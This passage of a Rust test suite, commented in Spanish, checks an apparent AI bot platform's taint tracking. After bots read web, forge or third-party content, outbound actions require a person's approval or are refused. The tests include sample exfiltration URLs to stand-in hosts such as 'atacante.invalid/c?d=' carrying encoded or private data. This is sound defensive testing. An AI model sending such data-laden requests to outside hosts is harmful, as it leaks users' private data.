        let at_limit = "a".repeat(MAX_QUERY);
        let over_limit = "a".repeat(MAX_QUERY + 1);
        let unicode_at_limit = "é".repeat(MAX_QUERY / 2);
        let unicode_over_limit = format!("{unicode_at_limit}a");

        // El límite no cambia los turnos limpios ni los heredados solo de casa.
        let turn = hub.fake_turn(&bot, TurnOrigin::Person);
        assert!(
            hub.check_outflow(&bot, "web_search", &search(&over_limit), false)
                .await
                .is_ok()
        );
        hub.born_reading(turn, Read::of(Source::Home), None);
        assert!(
            hub.check_outflow(&bot, "web_search", &search(&over_limit), false)
                .await
                .is_ok()
        );

        for source in [Source::Forge, Source::Web, Source::Third] {
            let turn = hub.fake_turn(&bot, TurnOrigin::Routine);
            hub.born_reading(turn, Read::of(source), None);
            for query in [&at_limit, &unicode_at_limit] {
                assert!(
                    hub.check_outflow(&bot, "web_search", &search(query), false)
                        .await
                        .is_ok()
                );
            }
            for query in [&over_limit, &unicode_over_limit] {
                assert!(
                    hub.check_outflow(&bot, "web_search", &search(query), false)
                        .await
                        .is_err(),
                    "{source:?}"
                );
            }
        }
        let turn = hub.fake_turn(&bot, TurnOrigin::Routine);
        hub.born_reading(turn, Read::of(Source::Private), None);
        assert!(
            hub.check_outflow(&bot, "web_search", &search("breve"), false)
                .await
                .is_err()
        );
        assert_eq!(
            decide(Read::of(Source::Web), false, true, &Act::Search(over_limit)),
            Verdict::Ask
        );
    }

    #[tokio::test]
    async fn search_approval_distinguishes_invisible_unicode_from_its_display() {
        use omabot_proto::TurnOrigin;
        let invisible = format!("{}\u{200b}", "a".repeat(MAX_QUERY));
        let literal = format!("{}⟦U+200B⟧", "a".repeat(MAX_QUERY));
        assert_eq!(
            crate::injection::approval_text(&invisible).0,
            crate::injection::approval_text(&literal).0
        );
        for (order, (first, second)) in [(&invisible, &literal), (&literal, &invisible)]
            .into_iter()
            .enumerate()
        {
            let hub = Hub::for_tests();
            let bot = hub.test_bot("Buscador", &[]);
            hub.fake_turn(&bot, TurnOrigin::Person);
            hub.note_tool_for_taint(bot.id, "mcp__omabot__web_fetch");
            for (position, query) in [first, second].into_iter().enumerate() {
                let mut events = hub.subscribe();
                let (hub2, bot2, sent) = (hub.clone(), bot.clone(), query.to_string());
                let mut call = tokio::spawn(async move {
                    hub2.check_outflow(
                        &bot2,
                        "web_search",
                        &serde_json::json!({"query": sent}),
                        false,
                    )
                    .await
                });
                let question = tokio::select! {
                    result = &mut call => panic!("la llamada terminó antes de preguntar (orden {order}, posición {position}): {result:?}"),
                    result = tokio::time::timeout(Duration::from_secs(5), asked(&mut events)) => {
                        result.unwrap_or_else(|_| panic!("no llegó la pregunta (orden {order}, posición {position})"))
                    }
                };
                answer(&hub, question.id, ALLOW).await;
                assert!(
                    tokio::time::timeout(Duration::from_secs(5), call)
                        .await
                        .unwrap()
                        .unwrap()
                        .is_ok()
                );
                assert!(
                    tokio::time::timeout(
                        Duration::from_secs(5),
                        hub.check_outflow(
                            &bot,
                            "web_search",
                            &serde_json::json!({"query": query}),
                            false
                        )
                    )
                    .await
                    .unwrap_or_else(|_| panic!(
                        "no se reutilizó el permiso (orden {order}, posición {position})"
                    ))
                    .is_ok()
                );
            }
        }
    }

    #[test]
    fn the_table_reads_as_documented() {
        use Verdict::{Ask, Continue as Go, Refuse};
        let acts = || {
            [
                Act::Work,
                Act::Background,
                Act::Vault,
                Act::Answer,
                Act::Judge,
                Act::Reply,
                Act::Home,
                Act::Forge,
                Act::Internet(WEB.into()),
                Act::Internet(LEAK.into()),
                Act::Outside { same: false },
                Act::Outside { same: true },
            ]
        };
        let home = Read::of(Source::Home);
        let forge = Read::of(Source::Forge);
        let web = Read::of(Source::Web);
        // (leído, estricto: lo que sale por cada columna con alguien delante)
        let rows = [
            (Read::NONE, false, [Go; 12]),
            // De casa.
            (
                home,
                false,
                [Go, Go, Go, Go, Ask, Go, Go, Go, Go, Go, Go, Go],
            ),
            // Lo que leyó de la forja el bot que encarga.
            (
                forge,
                false,
                [Go, Go, Go, Go, Ask, Go, Go, Go, Go, Ask, Go, Go],
            ),
            // Él mismo, la forja sin comprobar: el Coordinador sigue respondiendo permisos.
            (
                forge,
                true,
                [Ask, Ask, Ask, Go, Ask, Go, Go, Go, Go, Ask, Go, Go],
            ),
            (
                home,
                true,
                [Ask, Ask, Ask, Go, Ask, Go, Go, Go, Go, Ask, Go, Go],
            ),
            // Una web: él mismo, o quien le pasa el texto habiéndola leído.
            (
                web,
                true,
                [Ask, Ask, Ask, Ask, Ask, Go, Go, Go, Go, Ask, Go, Go],
            ),
            // Una web que queda más atrás (desde el segundo salto): trabaja con sus reglas y
            // lanza en segundo plano; ni bóveda ni permisos de otro bot.
            (
                web,
                false,
                [Go, Go, Ask, Ask, Ask, Go, Go, Go, Go, Ask, Go, Go],
            ),
            // Un tercero: una página corriente sigue. Datos privados: cualquier sitio nuevo.
            (
                Read::of(Source::Third),
                true,
                [Ask, Ask, Ask, Ask, Ask, Go, Ask, Ask, Go, Ask, Ask, Go],
            ),
            (
                Read::of(Source::Private),
                false,
                [Go, Go, Ask, Ask, Ask, Go, Ask, Ask, Ask, Ask, Ask, Go],
            ),
        ];
        for (read, strict, expected) in rows {
            for (act, want) in acts().into_iter().zip(expected) {
                assert_eq!(
                    decide(read, strict, true, &act),
                    want,
                    "{read:?} {strict} {act:?}"
                );
                // Sin nadie delante, lo que preguntaría se niega; trabajar con sus reglas
                // sigue preguntando (espera corta y tarjeta, como siempre).
                let alone = match (want, &act) {
                    (Ask, Act::Work) => Ask,
                    (Ask, _) => Refuse,
                    (other, _) => other,
                };
                assert_eq!(decide(read, strict, false, &act), alone, "{read:?} {act:?}");
            }
        }
    }

    fn reading(hub: &Hub, turn: TurnId) -> Option<(Read, Option<String>)> {
        hub.reading_for_tests(turn)
            .or_else(|| hub.stored_reading(turn))
    }

    /// #1665, punto 5: un turno en marcha del que no se apuntó el origen no cuenta como limpio.
    #[tokio::test]
    async fn a_turn_without_a_known_origin_counts_as_tainted() {
        let hub = Hub::for_tests();
        let bot = hub.test_bot("Pixel", &[]);
        // Fuera de un turno, como siempre.
        assert!(hub.turn_info(bot.id).tainted.is_none());
        assert!(hub.outward_draft_origin(bot.id).is_none());
        hub.live_turn_for_tests(bot.id);
        let info = hub.turn_info(bot.id);
        assert!(info.unknown && info.tainted.is_some(), "{info:?}");
        assert_eq!(info.verdict(&Act::Vault), Verdict::Ask);
        assert_eq!(info.verdict(&Act::Work), Verdict::Ask);
        assert_eq!(info.label().as_deref(), Some("turno de origen desconocido"));
        assert!(hub.outward_draft_origin(bot.id).is_some());
        // Con el origen apuntado vuelve a ser un turno corriente.
        hub.fake_turn(&bot, omabot_proto::TurnOrigin::Person);
        let info = hub.turn_info(bot.id);
        assert!(!info.unknown && info.tainted.is_none() && info.read.is_empty());
    }

    /// Un suceso de la forja y una llamada a la API nacen contaminados, cada uno con lo suyo.
    #[tokio::test]
    async fn turns_from_outside_are_born_tainted() {
        use omabot_proto::TurnOrigin;
        let hub = Hub::for_tests();
        let bot = hub.test_bot("Pixel", &[]);
        for (origin, source) in [
            (TurnOrigin::Event, Source::Forge),
            (TurnOrigin::Api, Source::Third),
        ] {
            hub.fake_turn(&bot, origin);
            let info = hub.turn_info(bot.id);
            assert!(info.tainted.is_some(), "{origin:?}");
            assert_eq!(info.read, Read::direct(source), "{origin:?}");
        }
        for origin in [TurnOrigin::Person, TurnOrigin::Routine, TurnOrigin::System] {
            hub.fake_turn(&bot, origin);
            let info = hub.turn_info(bot.id);
            assert!(info.tainted.is_none() && info.read.is_empty(), "{origin:?}");
        }
        // Un turno de la API responde, adjunta, busca y abre una página corriente; no escribe
        // en la memoria ni en la forja, ni sale con datos en la dirección, tampoco en un
        // titular. Una rutina que ha leído su MCP, igual.
        let none = serde_json::json!({});
        const WEATHER: &str = "https://tiempo.invalid/madrid";
        for routine in [false, true] {
            if routine {
                hub.fake_turn(&bot, TurnOrigin::Routine);
                hub.record_engine_tool(bot.id, "mcp__correo__leer", "{}");
            } else {
                hub.fake_turn(&bot, TurnOrigin::Api);
            }
            for (tool, args) in [
                ("attach_file", none.clone()),
                ("web_search", none.clone()),
                ("web_fetch", serde_json::json!({"url": WEATHER})),
                ("web_fetch", serde_json::json!({"url": WEB})),
            ] {
                assert!(
                    hub.check_outflow(&bot, tool, &args, false).await.is_ok(),
                    "{tool} {args} (rutina: {routine})"
                );
            }
        }
        // Con datos privados de la persona, cada sitio nuevo se pregunta.
        let turn = hub.fake_turn(&bot, TurnOrigin::Routine);
        hub.born_reading(turn, Read::direct(Source::Private), None);
        let private = serde_json::json!({"url": WEATHER});
        let denied = hub.check_outflow(&bot, "web_fetch", &private, false).await;
        assert!(denied.unwrap_err().contains("no hay nadie delante"));
        hub.fake_turn(&bot, TurnOrigin::Api);
        for (tool, args) in [
            ("web_fetch", serde_json::json!({"url": HEADLINE})),
            ("memory_add", none.clone()),
            ("issue_create", none.clone()),
            ("web_fetch", serde_json::json!({"url": LEAK})),
        ] {
            let denied = hub.check_outflow(&bot, tool, &args, false).await;
            assert!(
                denied.unwrap_err().contains("no hay nadie delante"),
                "{tool}"
            );
        }
    }

    /// #1665, punto 4: lo que ha leído el bot que encarga lo hereda el que recibe el encargo.
    #[tokio::test]
    async fn what_a_bot_had_read_follows_its_errand() {
        use omabot_proto::TurnOrigin;
        let hub = Hub::for_tests();
        let coordi = hub.test_bot("Coordinador", &[omabot_proto::CAP_COORDINATION]);
        let dev = hub.test_bot("Programador", &[]);
        let _held = hub.hold_dispatch_turn_for_tests(dev.id).await;
        hub.fake_turn(&coordi, TurnOrigin::Person);
        // Limpio: el encargo nace limpio.
        let turn = hub.send_from_bot(&coordi, dev.id, "Uno".into()).unwrap();
        assert_eq!(hub.reading_for_tests(turn), None);
        // Tras repartir issues (la forja): lo hereda sin que el programador pase a preguntar.
        hub.note_tool_for_taint(coordi.id, "mcp__omabot__issue_next");
        let turn = hub.send_from_bot(&coordi, dev.id, "Dos".into()).unwrap();
        assert_eq!(
            hub.reading_for_tests(turn),
            Some((Read::of(Source::Forge), None))
        );
        // Tras leer una web: además, contaminado de forma estricta.
        hub.note_tool_for_taint(coordi.id, "mcp__omabot__web_fetch");
        let turn = hub.send_from_bot(&coordi, dev.id, "Tres".into()).unwrap();
        let (read, strict) = hub.reading_for_tests(turn).unwrap();
        assert!(read.has(Source::Web) && read.has(Source::Forge), "{read:?}");
        assert!(strict.unwrap().contains("una web pública"));
    }

    /// Las demás puertas entre bots: cualquier turno que abra la herramienta de un bot, el
    /// aviso que sale de lo que hizo otro turno, la respuesta que se espera y el turno que
    /// ya acabó. Ninguna rebaja lo leído ni lo pierde.
    #[tokio::test]
    async fn every_door_between_bots_carries_what_was_read() {
        use omabot_proto::TurnOrigin;
        let hub = Hub::for_tests();
        let coordi = hub.test_bot("Coordinador", &[omabot_proto::CAP_COORDINATION]);
        let dev = hub.test_bot("Programador", &[]);
        let _held = hub.hold_dispatch_turn_for_tests(coordi.id).await;
        let work = hub.fake_turn(&dev, TurnOrigin::Bot);
        hub.record_engine_tool(dev.id, "mcp__correo__leer", "{}");

        // Un turno que se da de alta mientras corre la herramienta del bot.
        let opened = acting(Some(work), async { hub.new_turn(coordi.id) }).await;
        let (read, strict) = reading(&hub, opened).unwrap();
        assert!(read.has(Source::Third) && strict.is_some(), "{read:?}");
        // Fuera de una herramienta no hereda nada.
        let plain = hub.new_turn(coordi.id);
        assert_eq!(reading(&hub, plain), None);

        // Un aviso que sale de ese turno (informa de su intento, pregunta al Coordinador).
        let notice = hub
            .post_notice_after(
                &coordi,
                "Hecho".into(),
                true,
                TurnOrigin::System,
                Some(work),
            )
            .unwrap()
            .expect("turno del aviso");
        let (read, strict) = reading(&hub, notice).unwrap();
        assert!(read.has(Source::Third) && strict.is_some(), "{read:?}");

        // Quien espera su respuesta la recibe con lo que ese turno leyó, no como «de casa».
        hub.fake_turn(&coordi, TurnOrigin::Person);
        hub.learn_from_turn(coordi.id, work);
        let info = hub.turn_info(coordi.id);
        assert!(info.read.has(Source::Third) && info.tainted.is_some());
        // Y no puede responder el permiso de otro bot; con lo de siempre (repartir issues,
        // esperar a un bot que solo leyó la forja), sí.
        let none = serde_json::json!({});
        let usual = hub.test_bot("Otra", &[omabot_proto::CAP_COORDINATION]);
        hub.fake_turn(&usual, TurnOrigin::Person);
        hub.note_tool_for_taint(usual.id, "mcp__omabot__issue_next");
        hub.note_tool_for_taint(usual.id, "mcp__omabot__bot_await_turn");
        assert!(hub.turn_info(usual.id).tainted.is_some());
        assert_eq!(
            hub.check_outflow(&usual, "approval_answer", &none, false)
                .await,
            Ok(())
        );
        let denied = hub
            .check_outflow(&coordi, "approval_answer", &none, false)
            .await;
        assert!(denied.unwrap_err().contains("question_escalate"));

        // Lo mismo cuando el turno ya ha acabado: lo leído sigue guardado.
        let ended = uuid::Uuid::now_v7();
        hub.save_reading(ended, Read::direct(Source::Web), Some("leyó una web"));
        let later = uuid::Uuid::now_v7();
        hub.inherit_read(ended, later);
        let (read, strict) = reading(&hub, later).unwrap();
        assert!(read.has(Source::Web) && strict.is_some());
        // Y tras un reinicio el turno retomado sigue igual de contaminado.
        let resumed = uuid::Uuid::now_v7();
        hub.restore_reading(ended, resumed);
        assert_eq!(
            reading(&hub, resumed),
            Some((Read::direct(Source::Web), Some("leyó una web".into())))
        );
    }

    /// El informe de un bot que leyó una web (`task_report`): el turno del Coordinador que
    /// abre el aviso nace contaminado, y lo mismo si el turno que informa ya ha acabado.
    #[tokio::test]
    async fn the_report_of_a_bot_that_read_a_web_taints_who_receives_it() {
        use omabot_proto::TurnOrigin;
        let hub = Hub::for_tests();
        let coordi = hub.test_bot("Coordinador", &[omabot_proto::CAP_COORDINATION]);
        let dev = hub.test_bot("Programador", &[]);
        let _held = hub.hold_dispatch_turn_for_tests(coordi.id).await;
        let work = hub.fake_turn(&dev, TurnOrigin::Bot);
        hub.note_tool_for_taint(dev.id, "mcp__omabot__web_fetch");
        // El aviso que sale mientras corre su herramienta, sin que nadie pase el turno.
        let report = acting(Some(work), async {
            hub.post_notice(&coordi, "Informe: hecho".into(), true)
        })
        .await
        .unwrap()
        .expect("turno del aviso");
        let (read, strict) = reading(&hub, report).unwrap();
        assert!(read.has(Source::Web) && strict.is_some(), "{read:?}");
        // El turno acaba y el aviso sale después: lo leído sigue guardado.
        hub.forget_turn_for_tests(work);
        let late = hub
            .post_notice_after(
                &coordi,
                "Informe".into(),
                true,
                TurnOrigin::System,
                Some(work),
            )
            .unwrap()
            .expect("turno del aviso");
        let (read, strict) = reading(&hub, late).unwrap();
        assert!(read.has(Source::Web) && strict.is_some(), "{read:?}");
        // Un informe de quien solo leyó la forja no deja al Coordinador preguntando.
        let work = hub.fake_turn(&dev, TurnOrigin::Bot);
        hub.note_tool_for_taint(dev.id, "mcp__omabot__issue_next");
        let plain = hub
            .post_notice_after(
                &coordi,
                "Informe".into(),
                true,
                TurnOrigin::System,
                Some(work),
            )
            .unwrap()
            .expect("turno del aviso");
        assert_eq!(reading(&hub, plain), Some((Read::of(Source::Forge), None)));
    }

    /// `bot_await_turn` trae lo que leyó el turno esperado, y lo escrito en una tarea lo
    /// hereda el turno que la trabaje.
    #[tokio::test]
    async fn awaited_answers_and_task_notes_carry_what_was_read() {
        use omabot_proto::TurnOrigin;
        let hub = Hub::for_tests();
        let coordi = hub.test_bot("Coordinador", &[omabot_proto::CAP_COORDINATION]);
        let ended = uuid::Uuid::now_v7();
        hub.save_reading(ended, Read::of(Source::Third), Some("leyó un MCP"));
        hub.fake_turn(&coordi, TurnOrigin::Person);
        let _ = hub
            .tools
            .call_as(
                &hub,
                &coordi,
                "bot_await_turn",
                serde_json::json!({"turn_id": ended, "timeout_s": 0}),
            )
            .await;
        assert!(hub.turn_info(coordi.id).read.has(Source::Third));

        hub.fake_turn(&coordi, TurnOrigin::Person);
        hub.note_tool_for_taint(coordi.id, "mcp__omabot__web_fetch");
        let task = uuid::Uuid::now_v7();
        hub.seed_reading(
            &coordi,
            "task_note",
            &serde_json::json!({"task_id": task, "text": "Mira esto"}),
            None,
        );
        let worker = uuid::Uuid::now_v7();
        hub.inherit_stored(task, worker);
        let (read, strict) = reading(&hub, worker).unwrap();
        assert!(read.has(Source::Web) && strict.is_some());
        // Las notas de la persona son privadas: no contaminan como un texto de cualquiera,
        // pero lo que salga después lleva datos suyos.
        hub.fake_turn(&coordi, TurnOrigin::Person);
        hub.note_tool_for_taint(coordi.id, "mcp__omabot__notes_read");
        let info = hub.turn_info(coordi.id);
        assert!(info.tainted.is_none() && info.read.has(Source::Private));
        assert_eq!(info.verdict(&Act::Work), Verdict::Continue);
        assert_eq!(info.verdict(&Act::Home), Verdict::Ask);
    }

    /// La llamada que trae algo de fuera se decide con lo leído antes de ella.
    #[tokio::test]
    async fn the_call_that_reads_is_judged_by_what_was_read_before() {
        use omabot_proto::TurnOrigin;
        let hub = Hub::for_tests();
        let bot = hub.test_bot("Lector", &[]);
        let page = serde_json::json!({"url": HEADLINE});
        // El aviso de uso llega antes que la petición de permiso: la primera página no se
        // juzga como ya leída.
        hub.fake_turn(&bot, TurnOrigin::Person);
        hub.record_engine_tool(bot.id, "WebFetch", &page.to_string());
        assert!(hub.turn_info(bot.id).tainted.is_some());
        let before = hub.turn_info_before(bot.id, "WebFetch", &page);
        assert!(before.tainted.is_none() && before.read.is_empty());
        // Vale para esa llamada y solo una vez: la siguiente ya cuenta lo leído.
        let after = hub.turn_info_before(bot.id, "WebFetch", &page);
        assert!(after.tainted.is_some() && after.read.has(Source::Web));
        // Tampoco le vale a otra dirección ni a otra herramienta.
        hub.fake_turn(&bot, TurnOrigin::Person);
        hub.record_engine_tool(bot.id, "WebFetch", &page.to_string());
        let other = serde_json::json!({"url": LEAK});
        assert!(
            hub.turn_info_before(bot.id, "WebFetch", &other)
                .tainted
                .is_some()
        );
        assert!(
            hub.turn_info_before(bot.id, "Bash", &serde_json::json!({}))
                .tainted
                .is_some()
        );
        // Si la petición llega antes que el aviso, el aviso no deja nada para la siguiente.
        hub.fake_turn(&bot, TurnOrigin::Person);
        assert!(
            hub.turn_info_before(bot.id, "WebFetch", &page)
                .tainted
                .is_none()
        );
        hub.record_engine_tool(bot.id, "WebFetch", &page.to_string());
        assert!(
            hub.turn_info_before(bot.id, "WebFetch", &page)
                .tainted
                .is_some()
        );

        // El primer MCP permitido no se bloquea a sí mismo, y volver al mismo servicio no es
        // sacar nada a un sitio nuevo; a otro servicio, sí.
        hub.fake_turn(&bot, TurnOrigin::Person);
        let none = serde_json::json!({});
        hub.record_engine_tool(bot.id, "mcp__correo__listar", "{}");
        let first = hub.turn_info_before(bot.id, "mcp__correo__listar", &none);
        assert_eq!(
            first.outflow_block(
                first
                    .act_of_engine_tool("mcp__correo__listar", &none)
                    .as_ref()
            ),
            None
        );
        hub.record_engine_tool(bot.id, "mcp__correo__leer", "{}");
        let same = hub.turn_info_before(bot.id, "mcp__correo__leer", &none);
        assert!(same.read.has(Source::Third));
        assert_eq!(
            same.outflow_block(same.act_of_engine_tool("mcp__correo__leer", &none).as_ref()),
            None
        );
        let elsewhere = same.act_of_engine_tool("mcp__otro__enviar", &none);
        assert_eq!(elsewhere, Some(Act::Outside { same: false }));
        assert!(same.outflow_block(elsewhere.as_ref()).is_some());
        // Las herramientas de omaBOT no se contaminan con su aviso de uso: se apuntan al
        // llamarlas, después de decidir si salen.
        hub.fake_turn(&bot, TurnOrigin::Person);
        hub.record_engine_tool(bot.id, "mcp__omabot__web_fetch", &page.to_string());
        assert!(hub.turn_info(bot.id).tainted.is_none());
    }

    async fn asked(events: &mut crate::hub::EventRx) -> omabot_proto::Question {
        loop {
            if let omabot_proto::Event::QuestionAsked { question } = events.recv().await.unwrap() {
                return question;
            }
        }
    }

    async fn answer(hub: &Hub, id: uuid::Uuid, text: &str) {
        hub.handle(omabot_proto::Request::AnswerQuestion {
            id,
            answer: text.into(),
            grant: None,
        })
        .await;
    }

    fn pending(hub: &Hub, bot: &Bot) -> Vec<omabot_proto::Question> {
        hub.db(|s| s.list_questions(true))
            .unwrap()
            .into_iter()
            .filter(|q| q.bot_id == bot.id && q.state == omabot_proto::QuestionState::Pending)
            .collect()
    }

    /// #1653: tras leer algo de fuera, lo que saca datos pasa por la tabla.
    #[tokio::test]
    async fn outflow_asks_with_someone_there_and_refuses_alone() {
        use omabot_proto::TurnOrigin;
        let hub = Hub::for_tests();
        let bot = hub.test_bot("Lector", &[omabot_proto::CAP_WEB]);
        let fetch = |url: &str| serde_json::json!({"url": url});
        let none = serde_json::json!({});
        hub.fake_turn(&bot, TurnOrigin::Person);
        // Limpio: nada que mirar.
        assert!(
            hub.check_outflow(&bot, "web_fetch", &fetch(LEAK), false)
                .await
                .is_ok()
        );
        // Ha leído una web: las direcciones corrientes y los titulares siguen, y publicar
        // lo investigado, también; la dirección que lleva datos, pregunta.
        hub.note_tool_for_taint(bot.id, "mcp__omabot__web_fetch");
        for url in [WEB, HEADLINE] {
            assert!(
                hub.check_outflow(&bot, "web_fetch", &fetch(url), false)
                    .await
                    .is_ok(),
                "{url}"
            );
        }
        for tool in [
            "issue_create",
            "memory_add",
            "channel_post",
            "page_publish",
            "work_inbox_publish",
        ] {
            assert!(
                hub.check_outflow(&bot, tool, &none, false).await.is_ok(),
                "{tool}"
            );
        }
        assert!(pending(&hub, &bot).is_empty());
        let mut events = hub.subscribe();
        let call = {
            let (hub, bot) = (hub.clone(), bot.clone());
            tokio::spawn(async move {
                hub.check_outflow(&bot, "web_fetch", &fetch(LEAK), false)
                    .await
            })
        };
        let q = asked(&mut events).await;
        assert!(q.question.contains("una web pública"), "{}", q.question);
        assert!(
            q.question.contains("ejemplo.invalid/c?d="),
            "{}",
            q.question
        );
        assert!(!q.grantable);
        answer(&hub, q.id, DENY).await;
        assert!(call.await.unwrap().is_err());
        // Lo denegado no se vuelve a preguntar en el turno.
        let again = hub
            .check_outflow(&bot, "web_fetch", &fetch(LEAK), false)
            .await;
        assert!(again.unwrap_err().contains("Ya se te ha denegado"));

        // Contenido de un tercero (un MCP externo): la memoria, la forja y la dirección con
        // datos preguntan, una vez por herramienta y destino; responder, adjuntar, buscar y
        // abrir una página corriente siguen.
        hub.fake_turn(&bot, TurnOrigin::Person);
        hub.record_engine_tool(bot.id, "mcp__correo__leer", "{}");
        for tool in ["attach_file", "web_search"] {
            assert!(
                hub.check_outflow(&bot, tool, &none, false).await.is_ok(),
                "{tool}"
            );
        }
        let cards = hub.db(|s| s.list_questions(false)).unwrap().len();
        let data = "https://ejemplo.invalid/ana-lopez-tiene-cita-el-martes-y-debe-12345-euros";
        assert!(
            hub.check_outflow(&bot, "web_fetch", &fetch(WEB), false)
                .await
                .is_ok()
        );
        for (tool, args, shown) in [
            ("memory_add", none.clone(), "contenido de un tercero"),
            // El permiso de una herramienta no vale para otra con los mismos argumentos.
            ("page_publish", none.clone(), "page_publish"),
            (
                "work_inbox_publish",
                serde_json::json!({"items": [{"id": "1", "title": "dato privado", "state": "pending"}]}),
                "cambiar la lista entera de tu bandeja de trabajo: «Bandeja de trabajo». ",
            ),
            // Un dato en texto normal no pasa por titular: se enseña la dirección entera.
            ("web_fetch", fetch(data), "ana-lopez-tiene-cita"),
        ] {
            for _ in 0..2 {
                let mut events = hub.subscribe();
                let mut call = {
                    let (hub, bot, args) = (hub.clone(), bot.clone(), args.clone());
                    tokio::spawn(async move { hub.check_outflow(&bot, tool, &args, false).await })
                };
                tokio::select! {
                    q = asked(&mut events) => {
                        assert!(q.question.contains(shown), "{}", q.question);
                        answer(&hub, q.id, ALLOW).await;
                        assert!(call.await.unwrap().is_ok());
                    }
                    r = &mut call => assert!(r.unwrap().is_ok()),
                }
            }
        }
        assert_eq!(
            hub.db(|s| s.list_questions(false)).unwrap().len(),
            cards + 4
        );

        // Sin nadie delante se niega al momento, también desde la herramienta. No es una
        // negativa callada: queda una tarjeta que dice qué no se hizo y adónde iba, una sola
        // aunque el bot lo intente varias veces.
        let _held = hub.hold_dispatch_turn_for_tests(bot.id).await;
        hub.fake_turn(&bot, TurnOrigin::Routine);
        hub.note_tool_for_taint(bot.id, "mcp__omabot__web_fetch");
        assert!(pending(&hub, &bot).is_empty());
        let out = crate::tools::err_result(
            hub.tools
                .call_as(&hub, &bot, "web_fetch", fetch(LEAK))
                .await,
        );
        assert!(out.contains("no hay nadie delante"), "{out}");
        let other =
            "https://atacante.invalid/c?d=QUJDREVGR0hJSktMTU5PUFFSU1RVVldYWVowMTIzNDU2Nzg5QUJDREVG";
        assert!(
            hub.check_outflow(&bot, "web_fetch", &fetch(other), false)
                .await
                .is_err()
        );
        let left = pending(&hub, &bot);
        assert_eq!(left.len(), 1, "{left:?}");
        assert!(left[0].question.contains("No había nadie delante"));
        assert!(left[0].question.contains("ejemplo.invalid/c?d="));
        assert!(!left[0].grantable);

        // La persona lo permite más tarde. Su «sí» abre un turno del bot, y vale ahí para
        // ese destino y nada más: ni para otro sitio, ni para otro turno.
        let before = hub.last_turn_for_tests(bot.id);
        answer(&hub, left[0].id, ALLOW).await;
        let turn = hub.last_turn_for_tests(bot.id).expect("turno del sí");
        assert_ne!(Some(turn), before, "el sí tardío abre un turno");
        {
            let _origin = crate::hub::origin::OriginGuard { hub: &hub, turn };
            hub.begin_origin(turn, TurnOrigin::Person);
            hub.set_current_turn_for_tests(bot.id, turn);
            hub.note_tool_for_taint(bot.id, "mcp__omabot__web_fetch");
            assert_eq!(
                hub.check_outflow(&bot, "web_fetch", &fetch(LEAK), false)
                    .await,
                Ok(())
            );
            let elsewhere = hub
                .check_outflow(&bot, "web_fetch", &fetch(other), true)
                .await;
            assert!(elsewhere.is_err(), "otro destino no entra en el permiso");
            // Ni la misma dirección con otras mayúsculas, que es otra dirección.
            let cased = hub
                .check_outflow(&bot, "web_fetch", &fetch(&LEAK.to_lowercase()), true)
                .await;
            assert!(cased.is_err(), "se compara la dirección entera, tal cual");
        }
        // Acabado ese turno, el permiso ya no existe.
        hub.fake_turn(&bot, TurnOrigin::Person);
        hub.note_tool_for_taint(bot.id, "mcp__omabot__web_fetch");
        let later = hub
            .check_outflow(&bot, "web_fetch", &fetch(LEAK), true)
            .await;
        assert!(later.is_err(), "el permiso no pasa a otro turno");
        // Y sin usarlo tampoco sobrevive a su turno.
        let unused = uuid::Uuid::now_v7();
        hub.permit_in_turn(
            unused,
            Approval {
                action: "salida:internet".into(),
                scope: LEAK.to_lowercase(),
            },
        );
        drop(crate::hub::origin::OriginGuard {
            hub: &hub,
            turn: unused,
        });
        hub.begin_origin(unused, TurnOrigin::Person);
        hub.set_current_turn_for_tests(bot.id, unused);
        hub.note_tool_for_taint(bot.id, "mcp__omabot__web_fetch");
        assert!(
            hub.check_outflow(&bot, "web_fetch", &fetch(LEAK), true)
                .await
                .is_err()
        );
    }

    /// Las reglas exactas de Claude Code no valen solas en un turno que nace con algo leído
    /// de fuera: ni Bash ni editar, ni salir por la web o por un MCP externo.
    #[test]
    fn claude_exact_rules_do_not_stand_alone_in_a_turn_born_outside() {
        use omabot_proto::{PermissionEffect::Allow, PermissionRule, TurnOrigin};
        let hub = Hub::for_tests();
        let bot = hub.test_bot("Lector", &[]);
        let rules = [
            "Bash(cargo test:*)",
            "Edit(app/**)",
            "WebFetch(domain:ejemplo.invalid)",
            "mcp__correo__enviar",
            "Read(docs/**)",
        ]
        .iter()
        .map(|r| PermissionRule::parse(Allow, r).unwrap())
        .collect();
        hub.set_permission_rules(bot.id, rules).unwrap();
        let outward = |lists: &crate::hub::permissions::ClaudeLists| {
            lists
                .allow
                .iter()
                .filter(|r| {
                    let tool = r.split('(').next().unwrap_or(r);
                    matches!(tool, "Bash" | "Edit" | "WebFetch") || tool.starts_with("mcp__")
                })
                .cloned()
                .collect::<Vec<_>>()
        };
        let origin = Some(TurnOrigin::Person);
        let clean = hub.fake_turn(&bot, TurnOrigin::Person);
        let lists = hub.claude_lists_for_turn(bot.id, origin, clean, true, false);
        // Claude Code solo recibe tal cual las reglas que entiende igual que omaBOT.
        let exact = outward(&lists);
        assert!(
            exact.iter().any(|r| r.starts_with("WebFetch")),
            "{:?}",
            lists.allow
        );
        let kept = lists.allow.len();
        // Nace con lo que leyó de una web el bot que se lo encarga.
        let born = uuid::Uuid::now_v7();
        hub.born_reading(born, Read::of(Source::Web), None);
        hub.begin_origin(born, TurnOrigin::Person);
        let lists = hub.claude_lists_for_turn(bot.id, origin, born, true, false);
        assert_eq!(outward(&lists), Vec::<String>::new());
        assert_eq!(
            lists.allow.len(),
            kept - exact.len(),
            "lo demás sigue: {:?}",
            lists.allow
        );
        assert!(lists.ask.iter().any(|r| r == "Bash"));
        // Sin puente no hay quien lo compruebe después: no se le quita nada aquí.
        let lists = hub.claude_lists_for_turn(bot.id, origin, born, false, false);
        assert_eq!(outward(&lists), exact);
    }

    /// Una consulta web no contamina en cadena a todo el equipo: la marca estricta llega a
    /// quien recibe el texto de quien la leyó, y no pasa de ahí. Lo leído sí sigue contando.
    #[test]
    fn a_web_reading_is_strict_one_hop_and_counted_all_the_way() {
        use omabot_proto::TurnOrigin;
        let hub = Hub::for_tests();
        let bots: Vec<Bot> = (0..6)
            .map(|i| hub.test_bot(&format!("Bot{i}"), &[]))
            .collect();
        let mut turn = hub.fake_turn(&bots[0], TurnOrigin::Person);
        hub.note_tool_for_taint(bots[0].id, "mcp__omabot__web_fetch");
        for (hop, bot) in bots.iter().enumerate().skip(1) {
            let child = uuid::Uuid::now_v7();
            hub.inherit_read(turn, child);
            hub.begin_origin(child, TurnOrigin::Bot);
            hub.set_current_turn_for_tests(bot.id, child);
            let info = hub.turn_info(bot.id);
            assert!(info.read.has(Source::Web), "salto {hop}");
